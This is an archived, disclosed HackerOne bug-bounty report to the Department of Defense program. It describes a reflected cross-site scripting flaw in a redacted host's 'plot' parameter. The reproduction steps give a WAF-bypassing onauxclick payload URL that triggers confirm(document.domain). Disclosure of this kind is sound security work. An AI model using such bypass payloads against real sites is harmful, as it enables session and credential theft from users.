---
title: "Reflected XSS | https://████████"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1736433"
url: https://hackerone.com/reports/1736433
severity: medium
state: closed
published: 2022-11-18
submitted: 2022-10-16
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS | https://████████

## Report Details
- **Report ID**: 1736433
- **URL**: https://hackerone.com/reports/1736433
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2022-10-16T00:49:16.504Z
- **Disclosed**: 2022-11-18T18:33:38.834Z

## Reporter
- **Username**: x3ph_
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
Summary

Hi team, there's a reflected XSS on https://████ using the `plot` param. There's a WAF in place but it's possible to bypass it.
Steps to reproduce

1. Click https://██████████/fcgi-bin/getplot.py?plot=aaa%3Ch1%20onauxclick=confirm(document.domain)%3ERIGHT%20CLICK%20HERE
2. Observe the popup showing document.domain when right clicking "RIGHT CLICK HERE"

███

## Impact

The attacker can trigger remote code execution on the victim’s browser, and steal credentials, sessions, and potentially send malware to the victim.

## System Host(s)
██████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
1. Click https://████████/fcgi-bin/getplot.py?plot=aaa%3Ch1%20onauxclick=confirm(document.domain)%3ERIGHT%20CLICK%20HERE
2. Observe the popup showing document.domain when right clicking "RIGHT CLICK HERE"

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
